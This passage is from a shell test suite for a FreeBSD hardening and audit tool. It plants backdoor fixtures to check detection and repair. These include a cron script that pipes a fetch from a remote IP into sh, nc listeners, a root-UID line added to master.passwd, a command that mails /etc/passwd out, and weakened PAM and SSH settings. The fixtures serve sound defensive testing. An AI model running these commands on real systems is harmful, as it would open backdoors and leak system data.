  check "both are fixed" test "$(stat -f '%Su %OLp' /usr/sbin/cron /etc/devd.conf | tr '\n' ' ')" = 'root 555 root 644 '
  undo; check "--undo brings back the owner" test "$(stat -f %Su /usr/sbin/cron)" = bob
  chown root /usr/sbin/cron; chgrp wheel /etc/devd.conf; chmod 644 /etc/devd.conf; pw groupdel grpc; umount /mnt/t
  audit permissions; check "stock files give no such alarm" no out 'Root uses this'

  printf 'EXTRA_PORTS="8080 5353/udp 6000-6010/tcp abc 99999"\n' > /root/q.conf
  check "EXTRA_PORTS: bare ports and ranges" test "$(lib 'load_config /root/q.conf; for p in $EXTRA_PORTS; do norm_port "$p"; done | tr "\n" " "')" = '8080/tcp 5353/udp 6000:6010/tcp '
  { cat "$CONF"; echo; echo 'EXTRA_PORTS="8080 abc"'; } > /root/q2.conf; cp /root/q2.conf "$CONF"
  audit firewall; check "a wrong EXTRA_PORTS entry is reported" out "WARN.*'abc' is not a port"

  conf 'ssh ftp nfs'; pw useradd ftp -d /var/ftp -s /usr/sbin/nologin; mkdir -p /var/ftp /srv; echo hello > /var/ftp/x.txt; chmod 755 /var/ftp /srv; chmod 644 /var/ftp/x.txt
  echo '/srv -network 10.9.9.0/24' > /etc/exports; sysrc ftpd_enable=YES nfs_server_enable=YES mountd_enable=YES rpcbind_enable=YES > /dev/null
  service ftpd start > /dev/null 2>&1; service nfsd start > /dev/null 2>&1; sleep 2; jailclient
  if ftpd; then check "(plant) FTP works without a firewall" getftp; else echo "SKIP this FreeBSD has no ftpd"; fi
  apply firewall; ! ftpd || check "the question says that a range is opened" out '\? Turn on pf.*49152:65535/tcp: file transfers of ftpd'
  check "pf is on" sh -c 'pfctl -s info | grep -q "Status: Enabled"'
  ! ftpd || check "passive FTP works through the firewall" getftp
  check "NFS clients can ask mountd" jexec cl timeout 20 showmount -e 10.9.9.1
  audit firewall; check "second audit accepts it" no out '^\[HIGH'
  sed -i '' '/49152/d' /etc/pf.conf; audit firewall; ! ftpd || check "a missing port in our own pf.conf is reported" out 'HIGH.*does not open.*49152:65535/tcp'
  nojail; pfoff; service nfsd stop > /dev/null 2>&1; service mountd stop > /dev/null 2>&1; service ftpd stop > /dev/null 2>&1; service rpcbind stop > /dev/null 2>&1
  sysrc ftpd_enable=NO nfs_server_enable=NO mountd_enable=NO rpcbind_enable=NO > /dev/null; sysrc -x mountd_flags; rm -f /etc/exports; pw userdel ftp; conf ssh

  kenv net.inet.ip.fw.default_to_accept=1 > /dev/null; sysrc firewall_enable=yes firewall_type=open firewall_quiet=YES > /dev/null; service ipfw start > /dev/null 2>&1
  audit firewall; check "an open ipfw is reported" out 'HIGH.*ipfw lets everything in'
  ipfw -q add 100 allow tcp from any to any 22; ipfw -q add 110 allow tcp from any 22 to any; ipfw -q add 64000 deny ip from any to any
  audit firewall; check "...but not behind a rule that denies everything" no out 'HIGH.*ipfw'
  service ipfw stop > /dev/null 2>&1; sysctl net.inet.ip.fw.enable=0 > /dev/null; sysrc -x firewall_enable firewall_type firewall_quiet

  cp /etc/ssh/sshd_config /root/sshd.keep; sysrc sshd_flags="-o PermitRootLogin=yes -o 'MaxAuthTries 9' -p 22" > /dev/null
  audit ssh; check "options in sshd_flags are reported" out 'HIGH.*sshd_flags.*PermitRootLogin=yes.*MaxAuthTries=9'
  apply ssh; check "only the unsafe ones are removed" test "$(sysrc -n sshd_flags)" = '-p 22'
  check "sshd runs without them" sh -c 'service sshd status && ! pgrep -f "sshd.*PermitRootLogin"'
  check "root login is off in the file too" grep -q '^PermitRootLogin no' /etc/ssh/sshd_config
  cat /root/sshd.keep > /etc/ssh/sshd_config; sysrc -x sshd_flags; service sshd restart > /dev/null
  printf 'MaxAuthTries 2\nLoginGraceTime 20\n' >> /etc/ssh/sshd_config; apply ssh
  check "stricter SSH values are kept" sh -c 'sshd -T | grep -qx "maxauthtries 2" && sshd -T | grep -qx "logingracetime 20"'
  cat /root/sshd.keep > /etc/ssh/sshd_config; printf 'AllowUsers root bob\nAuthorizedKeysCommand /usr/bin/true\nAuthorizedKeysCommandUser nobody\n' >> /etc/ssh/sshd_config
  apply ssh; check "AuthorizedKeysCommand is reported" out 'HIGH.*AuthorizedKeysCommand'
  check "AllowUsers without an admin is reported" out 'HIGH.*No authorized admin can log in'
  check "...and root is not locked out then" no sh -c 'sshd -T | grep -qx "permitrootlogin no"'
  cat /root/sshd.keep > /etc/ssh/sshd_config; service sshd reload > /dev/null

  mkdir -p /etc/rc.conf.d; echo 'rpcbind_enable="YES"' > /etc/rc.conf.d/rpcbind; service rpcbind start > /dev/null 2>&1
  apply services; check "a service in /etc/rc.conf.d is really switched off" no service rpcbind enabled; check "...and FIXED is right" out 'FIXED.*rpcbind is off'
  check "a restarted service has the normal umask" sh -c 'procstat -s "$(pgrep -x -o syslogd)" | grep -q " 022 "'
  rm /etc/rc.conf.d/rpcbind

  echo 'security.bsd.see_other_uids=1' > /etc/sysctl.conf.local; sysrc gateway_enable=YES > /dev/null; sysctl net.inet.tcp.blackhole=3 > /dev/null; bh=$(sysctl -n net.inet.tcp.blackhole)
  apply kernel; service sysctl restart > /dev/null 2>&1 || service sysctl start > /dev/null
  check "sysctl.conf.local does not win at the next boot" test "$(sysctl -n security.bsd.see_other_uids)" = 0
  check "gateway_enable is off" test "$(sysrc -n gateway_enable)" = NO; check "a higher blackhole value is kept" test "$(sysctl -n net.inet.tcp.blackhole)" = "$bh"
  rm /etc/sysctl.conf.local

  echo '* * * * * nc -l 5555' > /root/ct; crontab -u bob /root/ct; touch -t 202001010000 /var/cron/tabs; touch /root/stamp
  mkdir -p /data/dave /usr/home/eve/.ssh; pw useradd dave -d /data/dave -s /bin/sh; pw useradd eve -d /usr/home/eve -s /bin/sh
  echo 'nc -l 1 &' > /data/dave/.profile; echo '"|/var/db/x"' > /data/dave/.forward; echo 'ssh-ed25519 AAAA k' > /usr/home/eve/.ssh/authorized_keys; echo x > /data/dave/a.mp3
  echo '/var/db/x &' > /etc/daily.local; echo '/var/db/x &' >> /etc/rc.conf; printf 'multi="a\nb c\nd"\nref="${multi} e" # note\n' >> /etc/rc.conf; echo '/var/db/x &' >> /etc/rc.subr; echo 'true /var/db/x' | at now + 1 day 2> /dev/null
  mkdir -p /etc/rc.conf.d/cron /boot/loader.conf.d; echo '/var/db/y &' > /etc/rc.conf.d/cron/x; echo 'evil_load="YES"' > /boot/loader.conf.d/x.conf; sysrc kld_list='evil if_tap' > /dev/null
  cp /usr/bin/nc /var/db/mkd; /var/db/mkd -lk 7722 > /dev/null 2>&1 & sleep 1
  audit backdoors,files
  for t in 'data/dave/.profile' 'data/dave/.forward' 'eve/.ssh/authorized_keys' '/etc/daily.local' '/etc/rc.conf runs commands' '/etc/rc.conf.d/cron/x runs commands' '/etc/rc.subr was changed' 'at job' 'loader.conf.d/x.conf' 'kernel module evil, but there is no such module' 'no package listens on .*7722' 'Media file: /data/dave/a.mp3'; do check "audit reports: $t" out "^\[.*$t"; done
  check "values over several lines are no commands" no out '^ +[0-9]+:(multi|ref|b c)'; check "a module of FreeBSD gives no alarm" no out 'kld_list.*if_tap'
  apply backdoors
  check "cron notices that a job was disabled" sh -c 'grep -q "^# DISABLED" /var/cron/tabs/bob && [ -n "$(find /var/cron/tabs -maxdepth 0 -newer /root/stamp)" ]'
  check "the unknown listener is gone" no pgrep -f 'mkd -lk'
  touch -t 202001010000 /var/cron/tabs; undo; check "...also after --undo" test -n "$(find /var/cron/tabs -maxdepth 0 -newer /root/stamp)"
  rm -rf /etc/daily.local /etc/rc.conf.d/cron /boot/loader.conf.d/x.conf /data /usr/home/eve /var/db/mkd; cat $stock/rc.subr > /etc/rc.subr; crontab -u bob -r -f; pw userdel dave; pw userdel eve
  sed -i '' -e '/^\/var\/db/d' -e '/^multi="a$/,/^ref=/d' -e '/^kld_list/d' /etc/rc.conf; rm -f /var/at/jobs/*
}

apps() {
  # Services from packages: pkg install sudo bash vsftpd apache24 samba422
  command -v testparm > /dev/null && command -v httpd > /dev/null && [ -f /usr/local/etc/vsftpd.conf ] && [ -x /usr/local/bin/bash ] && command -v visudo > /dev/null ||
    { echo "SKIP apps (needs sudo bash vsftpd apache24 samba422)"; return; }
  echo 'Root!Pass2026x' | pw usermod root -h 0; echo 'Good!Pass2026x' | pw usermod alice -h 0
  A=/usr/local/etc/apache24/httpd.conf; V=/usr/local/etc/vsftpd.conf; M=/usr/local/etc/smb4.conf
  cp $V /root/v.keep; cp $A /root/a.keep; mkdir -p /srv/pub /var/ftp; chown root /var/ftp; chmod 755 /var/ftp; echo hello > /var/ftp/x.txt; chmod 644 /var/ftp/x.txt; id ftp > /dev/null 2>&1 || pw useradd ftp -d /var/ftp -s /usr/sbin/nologin
  printf '[global]\n  map to guest = Bad User\n[pub]\n  path = /srv/pub\n  guest ok = yes\n' > $M
  sed -i '' 's/^Listen 80$/Listen 8080/' $A
  sysrc apache24_enable=YES vsftpd_enable=YES samba_server_enable=YES > /dev/null
  sed -i '' -e 's/^listen=NO/listen=YES/' -e '/^listen_ipv6=/d' $V; grep -q '^background=' $V || echo background=YES >> $V        # vsftpd-ext does not start alone otherwise
  for x in apache24 vsftpd samba_server; do service $x stop > /dev/null 2>&1; done; service vsftpd start > /dev/null 2>&1; service samba_server start > /dev/null 2>&1; sleep 2
  conf 'ssh apache vsftpd samba'
  apply services
  check "a running Samba is not called stopped" out 'Critical service samba_server is on'
  check "Apache is started" service apache24 onestatus
  check "...with the normal umask" sh -c 'procstat -s "$(cat /var/run/httpd.pid)" | grep -q " 022 "'

  jailclient; check "(plant) FTP works without a firewall" getftp
  apply firewall; check "the real port of Apache is named" out '\? Turn on pf.*8080/tcp: apache24 listens there'
  check "Apache on port 8080 can be reached" jexec cl timeout 10 fetch -T 8 -qo /dev/null http://10.9.9.1:8080/
  check "passive FTP of vsftpd works" getftp; check "...with a small range" grep -q '^pasv_max_port=49252' $V
  nojail; pfoff

  audit apps
  check "anonymous FTP is reported" out 'HIGH.*vsftpd.*anonymous_enable'; check "Samba guests are reported" out 'HIGH.*Samba'; check "folder listings are reported" out 'HIGH.*Apache shows'
  apply apps
  check "vsftpd: anonymous is off" grep -q '^anonymous_enable=NO' $V; check "vsftpd runs" service vsftpd onestatus
  check "Samba: no guests, still valid" sh -c "testparm -s 2> /dev/null | grep -qi 'guest ok = yes'; test \$? = 1 && testparm -s > /dev/null 2>&1"; check "Samba runs" pgrep -x smbd
  check "Apache: no listings, still valid" sh -c "! grep -qE '^[[:space:]]*Options.*Indexes' $A && apachectl -t"; check "Apache hides its version" sh -c 'fetch -qo /dev/null http://127.0.0.1:8080/; printf "HEAD / HTTP/1.0\r\n\r\n" | nc -w 3 127.0.0.1 8080 | grep -qi "^Server: Apache.\{0,1\}$"'
  audit apps; check "second audit is clean" no out '^\[(CRITICAL|HIGH|WARN)'
  undo; check "--undo brings the settings back" sh -c "grep -q '^anonymous_enable=YES' $V && grep -q 'guest ok = yes' $M && ! grep -q DISABLED $M"
  cat /root/v.keep > $V; cat /root/a.keep > $A; service vsftpd restart > /dev/null 2>&1; service apache24 restart > /dev/null 2>&1

  audit files; check "pictures of a package give no warning" no out 'apache24/icons'
  chmod u+s /usr/local/bin/bash; apply permissions
  check "a SUID bash from a package is CRITICAL" out 'CRITICAL.*usr/local/bin/bash'; check "...and fixed" no test -u /usr/local/bin/bash

  X=/usr/local/etc/sudoers.d/x; mkdir -p ${X%/x}; echo 'alice, bob ALL=(ALL) ALL' > $X; chmod 440 $X; pw groupmod wheel -d alice
  apply sudo; check "a rule for 'alice, bob' keeps alice" sh -c 'sudo -l -U alice | grep -q "(ALL) ALL"'; check "...and names bob" out "HIGH.*gives sudo to bob"
  echo 'alice,root ALL=(ALL) ALL' > $X; audit sudo; check "a list of admins gives no alarm" no out 'HIGH.*sudoers.d/x'
  echo 'bob,mallory ALL=(ALL) ALL' > $X; apply sudo; check "a list without an admin is disabled" sh -c 'sudo -l -U bob | grep -q "not allowed"'
  echo 'bob ALL=(ALL) ALL' > $X; SUDO_USER=bob; export SUDO_USER; apply sudo; unset SUDO_USER; check "your own rule is reported, not disabled" sh -c "sudo -l -U bob | grep -q '(ALL) ALL' && grep -q 'HIGH.*bob' $OUT"
  rm $X; pw groupmod wheel -m alice

  # Two empty packages: a critical service that needs a "hacking tool", and one that is old and locked
  mkdir -p /root/pk/usr/local/etc/rc.d; printf '#!/bin/sh\n' > /root/pk/usr/local/etc/rc.d/lighttpd; chmod 755 /root/pk/usr/local/etc/rc.d/lighttpd
  man() { printf 'name: %s\nversion: 1.0.1\norigin: %s\ncomment: x\ndesc: x\nmaintainer: a@b.c\nwww: https://x.y\nprefix: /usr/local\n%s\n' "$1" "$2" "$3"; }
  man dirb x/dirb > /root/m1; man lighttpd www/lighttpd 'deps: { dirb: { origin: "x/dirb", version: "1.0.1" } }' > /root/m2; man minecraft-server games/minecraft-server > /root/m3
  : > /root/l1; echo /usr/local/etc/rc.d/lighttpd > /root/l2; echo /usr/local/etc/rc.d/minecraft > /root/l3; cp /root/pk/usr/local/etc/rc.d/lighttpd /root/pk/usr/local/etc/rc.d/minecraft
  for i in 1 2 3; do pkg create -M /root/m$i -p /root/l$i -r /root/pk -o /root/pk > /dev/null 2>&1; done; pkg add /root/pk/dirb-1.0.1.pkg /root/pk/lighttpd-1.0.1.pkg /root/pk/minecraft-server-1.0.1.pkg > /root/pk/log 2>&1
  check "(plant) the packages are installed" pkg info -e dirb lighttpd minecraft-server
  conf 'ssh lighttpd minecraft'; pkg lock -y dirb > /dev/null; audit updates; check "a locked package is reported" out 'HIGH.*Locked packages.*dirb'; pkg unlock -y dirb > /dev/null
  apply software; check "a tool that a critical service needs stays, with the service" pkg info -e dirb lighttpd; check "...and that is said" out 'dirb is not removed.*lighttpd'
  check "a critical game server stays" pkg info -e minecraft-server
  pkg delete -y dirb lighttpd minecraft-server > /dev/null 2>&1
}

harbor() {  # a server whose README needs things that look like malware
  py=$(find /usr/local/bin -name 'python3.[0-9]*' ! -name '*config' | head -n 1)
  for u in dana carol; do pw useradd $u -m -s /bin/sh; echo 'Harbor!Pass2026' | pw usermod $u -h 0; done; pw groupmod wheel -m dana; echo 'Root!Pass2026x' | pw usermod root -h 0
  pw useradd mallory -m -s /bin/sh; pw useradd invsvc -d /nonexistent -s /usr/sbin/nologin; pw useradd bkup -m -s /usr/sbin/nologin
  mkdir -p /home/dana/site /usr/local/libexec/inventoryd /var/db/inventory /srv/pbx /usr/local/etc/sudoers.d /home/alice/.ssh; echo '<h1>Harbor</h1>' > /home/dana/site/index.html; chmod 755 /home/dana /home/dana/site; chmod 644 /home/dana/site/index.html; chown -R dana /home/dana/site
  sed -i '' -e 's/^Listen 80$/Listen 8080/' -e 's#/usr/local/www/apache24/data#/home/dana/site#g' /usr/local/etc/apache24/httpd.conf
  echo 'boxes=12' > /var/db/inventory/stock.txt; chmod 666 /var/db/inventory/stock.txt; echo x > /srv/pbx/hold.mp3; echo x > /home/bob/song.mp3; echo x > /var/db/loose.txt; chmod 666 /var/db/loose.txt
  printf 'import http.server\nF="/var/db/inventory/stock.txt"\nclass H(http.server.BaseHTTPRequestHandler):\n  def do_GET(self):\n    self.send_response(200); self.end_headers(); self.wfile.write(open(F,"rb").read())\nhttp.server.ThreadingHTTPServer(("0.0.0.0",9100),H).serve_forever()\n' > /usr/local/libexec/inventoryd/server.py
  printf '#!/bin/sh\n# PROVIDE: inventoryd\n# REQUIRE: LOGIN\n. /etc/rc.subr\nname=inventoryd\nrcvar=inventoryd_enable\npidfile=/var/run/inventoryd.pid\ncommand=/usr/sbin/daemon\ncommand_args="-f -P /var/run/inventoryd.pid -u invsvc %s /usr/local/libexec/inventoryd/server.py"\nload_rc_config $name\nrun_rc_command "$1"\n' "$py" > /usr/local/etc/rc.d/inventoryd; chmod 755 /usr/local/etc/rc.d/inventoryd
  printf '#!/bin/sh\ndate > /home/dana/site/status.new && mv -f /home/dana/site/status.new /home/dana/site/status.html\n' > /usr/local/bin/statuspage; printf '#!/bin/sh\ntouch /var/backups/site.done\n' > /usr/local/sbin/nightly; chmod 755 /usr/local/bin/statuspage /usr/local/sbin/nightly
  printf '*\t*\t*\t*\t*\troot\t/usr/local/bin/statuspage\n' >> /etc/crontab; echo 'bkup ALL=(root) NOPASSWD: /usr/local/sbin/nightly' > /usr/local/etc/sudoers.d/bkup; echo 'alice ALL=(ALL) NOPASSWD: ALL' > /usr/local/etc/sudoers.d/a; chmod 440 /usr/local/etc/sudoers.d/*; echo '0 2 * * * /usr/local/bin/sudo -n /usr/local/sbin/nightly' | crontab -u bkup -
  echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl alice@laptop' > /home/alice/.ssh/authorized_keys; chown -R alice /home/alice/.ssh; echo '10.77.0.9 scanner1.harbor.example' >> /etc/hosts
  printf 'rdr pass inet proto tcp from any to any port 8200 -> 10.9.9.2 port 8200\npass all\n' > /etc/pf.conf
  sysrc apache24_enable=YES inventoryd_enable=YES pf_enable=YES syslogd_flags='-a 10.77.0.0/24:* -v' > /dev/null; service syslogd restart > /dev/null; service apache24 start > /dev/null 2>&1; service inventoryd start > /dev/null 2>&1; kldload pf 2> /dev/null; pfctl -ef /etc/pf.conf 2> /dev/null
  for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15; do sockstat -4lq | grep -q ':9100' && break; sleep 2; done
  cat > /root/README.txt << 'P'
Harbor Logistics runs its web site on this server (Apache, port 8080). The files are in Dana's home folder, /home/dana/site.
Our own program inventoryd (port 9100) must always be reachable. This machine is also the log server (syslog) for the gates.
Critical services: SSH, Apache, inventoryd, the reports jail, syslog.
Alice signs in with her key. The account bkup makes the backup with sudo, do not remove it.
Our network team uses nmap. The phone system plays /srv/pbx/hold.mp3. The scanners find us through scanner1.harbor.example.
P
  printf 'AUTHORIZED_ADMINS="alice dana"\nAUTHORIZED_USERS="bob carol"\nCRITICAL_SERVICES="ssh apache inventoryd jail syslog"\nREQUIRED_SOFTWARE="nmap"\n' > "$CONF"
}
web() { fetch -qo - "http://127.0.0.1:$1" 2> /dev/null | grep -q "$2"; }
needs_ok() {
  check "$1: the web site in Dana's home works" web 8080/ Harbor; check "$1: the own program answers" web 9100/ .
  check "$1: a page from /etc/crontab can be read" sh -c 'echo "umask 027" > /dev/null; rm -f /home/dana/site/status.html; su -c daemon root -c /usr/local/bin/statuspage; [ "$(( $(stat -f %Lp /home/dana/site/status.html) % 10 ))" -ge 4 ]'
  check "$1: the backup job works" sh -c 'rm -f /var/backups/site.done; su -m bkup -c "/usr/local/bin/sudo -n /usr/local/sbin/nightly"; test -f /var/backups/site.done'
  check "$1: the log server listens" sh -c 'sockstat -4l | grep -q "syslogd.*:514"'; check "$1: ...with its own settings" test "$(sysrc -n syslogd_flags)" = '-a 10.77.0.0/24:* -v'
  check "$1: the program can write its data" test "$(stat -f %Lp /var/db/inventory/stock.txt)" = 666; check "$1: accounts of programs stay" sh -c 'id invsvc && id bkup'; check "$1: nmap stays" pkg info -e nmap
}

needs() {
  harbor; needs_ok before
  sh "$S" --apply --yes --config "$CONF" > "$OUT" 2>&1 < /dev/null
  needs_ok "--yes"; check "--yes: a loose file is closed" test "$(stat -f %Lp /var/db/loose.txt)" = 664; check "--yes: NOPASSWD: ALL is gone" no grep -q NOPASSWD /usr/local/etc/sudoers.d/a
  check "--yes: homes without a service are closed" sh -c '[ "$(stat -f %Lp /home/carol)" = 750 ]'
  check "the README is found and shown" out 'README says about this'; check "its sentence stands next to the question" out 'phone system plays /srv/pbx/hold.mp3'
}

yesall() {  # the same server, every question answered with yes
  harbor; printf '#!/bin/sh\nfetch -qo - http://1.2.3.4/x | sh\n' > /usr/local/sbin/upd; printf '#!/bin/sh\n/tmp/.x/run\n' > /usr/local/sbin/upd2; chmod 755 /usr/local/sbin/upd*; echo '1 1 * * * root /usr/local/sbin/upd; /usr/local/sbin/upd2' >> /etc/crontab
  apply users,auth,sudo,permissions,firewall,services,apps,kernel,software,files,backdoors,logging
  check "yes: the web site in Dana's home works" web 8080/ Harbor; check "yes: the own program answers" web 9100/ .; check "yes: its files are there" ls /usr/local/libexec/inventoryd/server.py /usr/local/etc/rc.d/inventoryd
  check "yes: its account stays" id invsvc; check "yes: its port is open" grep -q 'port 9100' /etc/pf.conf; check "yes: Apache's port is open" grep -q 'port 8080' /etc/pf.conf; check "yes: log messages come in" grep -q 'udp to port 514' /etc/pf.conf
  check "yes: the redirection to the jail stays" sh -c 'pfctl -s nat | grep -q "10.9.9.2"'; check "yes: pf blocks" sh -c 'pfctl -s rules | grep -q "^block drop in log all"'; check "yes: nmap stays" pkg info -e nmap
  check "yes: a harmless program of a job stays" ls /usr/local/bin/statuspage; check "yes: programs of jobs that load or start malware go" no sh -c 'ls /usr/local/sbin/upd || ls /usr/local/sbin/upd2'
  check "yes: mallory and the song are gone" no sh -c 'id mallory || ls /home/bob/song.mp3'; check "yes: the log server listens" sh -c 'sockstat -4l | grep -q "syslogd.*:514"'
}

lists() {  # "none", empty lists, people who need a repair and not a deletion
  pw useradd dana -o -u 0 -g 0 -m -s /bin/sh; pw useradd carol -m -s /usr/sbin/nologin; pw useradd eve -m -s /bin/sh -w none; pw useradd frank -m -s /bin/sh -e 1; pw useradd lurk -u 999 -G wheel -s /bin/sh
  printf 'AUTHORIZED_ADMINS="alice dana"\nAUTHORIZED_USERS=""\nCRITICAL_SERVICES=""\nREQUIRED_SOFTWARES="x"\n' > "$CONF"; service rpcbind onestart > /dev/null
  apply users,services; check "an empty list deletes nobody" id bob; check "...and stops no service" service rpcbind onestatus; check "a wrong line in the config is reported" out 'Unknown line.*REQUIRED_SOFTWARES'
  printf 'AUTHORIZED_ADMINS="alice dana"\nAUTHORIZED_USERS="none"\nCRITICAL_SERVICES="none"\n' > "$CONF"; audit users; check "none is not a name" no out 'user none|Create none'; check "none means that nobody else is authorized" out 'Unauthorized user: bob'
  printf 'AUTHORIZED_ADMINS="alice dana"\nAUTHORIZED_USERS="bob carol eve frank"\nCRITICAL_SERVICES="none"\nREQUIRED_SOFTWARE="none"\n' > "$CONF"; apply users,services
  check "postgres loses its shell when nobody uses PostgreSQL" no sh -c 'grep "^postgres:" /etc/passwd | grep -q "/bin/sh$"'; pw usermod postgres -s /bin/sh
  printf 'AUTHORIZED_ADMINS="alice dana"\nAUTHORIZED_USERS="bob carol eve frank"\nCRITICAL_SERVICES="postgresql"\n' > "$CONF"; cp "$OUT" /root/o1; apply users; check "...but keeps it when PostgreSQL is critical" sh -c 'grep "^postgres:" /etc/passwd | grep -q "/bin/sh$"'
  check "an authorized second root gets an ordinary UID" test "$(id -u dana)" -ge 1000; check "...and stays admin, but wheel is not the own group" sh -c 'id -Gn dana | grep -qw wheel && [ "$(id -g dana)" != 0 ]'; check "...with the same password entry and a home" sh -c 'ls -d /home/dana && [ "$(stat -f %Su /home/dana)" = dana ]'
  check "an authorized user with nologin can sign in" sh -c 'pw usershow carol | grep -q /bin/sh'; check "...an expired one too" test "$(pw usershow frank | cut -d: -f7)" = 0; check "an empty password becomes a real one" sh -c 'grep "^eve:" /etc/master.passwd | grep -qF ":\$6\$"'
  check "an unknown system account is deleted" no id lurk; check "accounts of packages stay" sh -c 'id mysql && id postgres && id cyrus'; check "critical none: rpcbind is stopped" no service rpcbind onestatus
}

corners() {
  conf ssh; echo 'Root!Pass2026x' | pw usermod root -h 0; audit backdoors,kernel; cp "$OUT" /root/clean.out
  check "a clean system gives none of these alarms" no grep -E 'does not ship this file|start another program|immutable|access list|mailer.conf|by itself \(as root\)|libmap|mac_do|imitates' /root/clean.out
  grep -E -A4 'does not ship this file|start another program|immutable|access list|mailer.conf|by itself \(as root\)|libmap|mac_do|imitates' /root/clean.out | head -20 | sed 's/^/  clean: /'
  mkdir -p /opt/z /usr/local/etc/libmap.d /etc/syslog.d /etc/newsyslog.conf.d /usr/local/etc/pkg/repos; printf '#!/bin/sh\nexit 0\n' > /opt/z/run; chmod 755 /opt/z/run
  sed -i '' 's#^sendmail.*#sendmail /opt/z/run#' /etc/mail/mailer.conf; echo '*.* |/opt/z/run' > /etc/syslog.d/z.conf; echo 'cron_program="/opt/z/run"' >> /etc/rc.conf; printf 'path: ["/"]\ntrigger: { type: lua, script: "x" }\n' > /usr/local/share/pkg/triggers/z.ucl
  echo 'libopie.so.8 /opt/z/x.so' > /usr/local/etc/libmap.d/z.conf; echo x > /usr/local/etc/apache24/envvars.d/z.env; REPO=$(repo); echo "$REPO: { enabled: no }" > /usr/local/etc/pkg/repos/FreeBSD.conf; echo x > /etc/locked; chflags schg /etc/locked; echo 'alias su /opt/z/run' >> /root/.cshrc
  sed -i '' 's/pam_passwdqc.so.*/pam_passwdqc.so min=1,1,1,1,1 enforce=none/; s/^#password/password/' /etc/pam.d/passwd; sed -i '' '/pam_unix/ s/$/ nullok/' /etc/pam.d/sshd; sed -i '' 's/:tc=auth-defaults:/&/; s/^default:\\$/default:\\\n\t:passwordtime=10y:\\/' /etc/login.conf; cap_mkdb /etc/login.conf
  mkdir -p /usr/local/etc/sudoers.d; echo 'Defaults exempt_group=staff, targetpw' > /usr/local/etc/sudoers.d/z; chmod 440 /usr/local/etc/sudoers.d/z; sysctl vfs.usermount=1 > /dev/null
  mkdir -p /etc/rc.conf.d; echo 'sshd_flags="-oPermitRootLogin=yes"' > /etc/rc.conf.d/sshd
  audit auth,sudo,ssh,kernel,backdoors,updates
  for t in 'mailer.conf.*opt/z/run' 'does not ship this file.*syslog.d/z.conf' 'start another program' 'by itself .as root.*triggers/z.ucl' 'envvars.d/z.env' 'libmap.d/z.conf replaces' 'server off' 'immutable or append' 'alias can replace' 'lets weak passwords through' 'pam.d/sshd differs' 'passwordtime|10y' 'Risky sudo rule' 'overrides.*unsafe settings'; do check "audit reports: $t" out "$t"; done
  apply auth,sudo,ssh,kernel,backdoors,updates 
  check "mail is FreeBSD's own again" cmp /etc/mail/mailer.conf /var/db/etcupdate/current/etc/mail/mailer.conf; check "unowned triggers and settings are gone" no ls /usr/local/share/pkg/triggers/z.ucl /usr/local/etc/apache24/envvars.d/z.env /usr/local/etc/libmap.d/z.conf
  check "the package server is on" sh -c "pkg -vv | grep -A3 '^  $REPO: {' | grep -q 'enabled.*yes'"; check "short passwords are refused" no sh -c 'printf "ab1\nab1\n" | su bob -c "passwd -l"'; check "sshd asks for a password again" no grep -q nullok /etc/pam.d/sshd
  check "passwords expire in a year at most" sh -c 'grep -A9 "^default:" /etc/login.conf | grep -q passwordtime=90d'; check "the sudo defaults are off" no grep -q '^Defaults' /usr/local/etc/sudoers.d/z; check "vfs.usermount is off" test "$(sysctl -n vfs.usermount)" = 0
  check "root cannot use SSH through rc.conf.d" no sh -c 'ps -axww -o command | grep -i "[s]shd.*PermitRootLogin=yes" || grep -q PermitRootLogin=yes /etc/rc.conf.d/sshd'; check "single-user mode asks for a password" grep -q '^console.*insecure' /etc/ttys; check "DTrace only looks" grep -q 'allow_destructive_dtrace="0"' /boot/loader.conf
  audit kernel,backdoors; check "its own console line is no alarm" no out 'ttys was changed'
  chflags noschg /etc/locked
}

proof() {  # cases with which an independent check broke an earlier version
  lib() { ( CCP_LIB=1; . "$S"; TMP=/root/ltmp; BK=/root/lbk; MANIFEST=/root/lman; REPORT=/root/lrep; mkdir -p $TMP $BK; : > $MANIFEST; MODE=apply; rm -f $TMP/readme; "$@" ); }
  conf ssh; mkdir -p /usr/local/etc/sudoers.d; echo 'Root!Pass2026x' | pw usermod root -h 0
  pw useradd collector -m -s /bin/sh; pw useradd star -d /nonexistent -s /usr/sbin/nologin; pw useradd old -m -s /bin/sh; for u in collector old; do echo '5 5 * * * /usr/bin/true' | crontab -u $u -; done
  printf 'permit nopass collector\npermit nopass bob\npermit :wheel\n' > /usr/local/etc/doas.conf; printf 'collector ALL=(ALL) NOPASSWD: ALL\nbob ALL=(ALL) NOPASSWD: ALL\nalice ALL=(ALL) NOPASSWD: ALL\n' > /usr/local/etc/sudoers.d/a; chmod 440 /usr/local/etc/sudoers.d/a
  printf 'The server is a relay.\nSofia works through an SSH tunnel. The account collector starts the backup with doas.\nThe scanner finds valve01.example in the network.\n' > /root/README.txt
  pw usermod alice -h -; printf '10.9.9.2 valve01.example\n6.6.6.6 bank.example\n' >> /etc/hosts
  sh "$S" --apply --yes --config "$CONF" --only sudo > "$OUT" 2>&1 < /dev/null
  check "a job's account keeps doas and sudo without a password" sh -c 'grep -q "nopass collector" /usr/local/etc/doas.conf && grep -q "^collector.*NOPASSWD" /usr/local/etc/sudoers.d/a'
  check "an admin without a password keeps the own rule" grep -q '^alice.*NOPASSWD' /usr/local/etc/sudoers.d/a; check "...but the rule of somebody else is repaired" sh -c 'grep "^bob" /usr/local/etc/sudoers.d/a | grep -qv NOPASSWD'
  echo 'Good!Pass2026x' | pw usermod alice -h 0; sh "$S" --apply --yes --config "$CONF" --only sudo > "$OUT" 2>&1 < /dev/null; check "doas asks bob" sh -c 'grep bob /usr/local/etc/doas.conf | grep -qv nopass'
  audit backdoors,ssh; check "the README sentence about a name in /etc/hosts is shown" out 'scanner finds valve01'; check "a tunnel in the README keeps forwarding" out 'AllowTcpForwarding is not switched off'
  for x in 'pfctl -d' 'echo x::0:0::0:0::/root:/bin/sh >> /etc/master.passwd' 'mail -s x a@b.c < /etc/passwd' 'pw useradd z'; do printf '#!/bin/sh\n%s\n' "$x" > /root/h.sh; check "not harmless: $x" no lib harmless_script /root/h.sh; done
  printf '#!/bin/sh\ndate > /var/www/x\n' > /root/h.sh; check "harmless: writes a page" lib harmless_script /root/h.sh
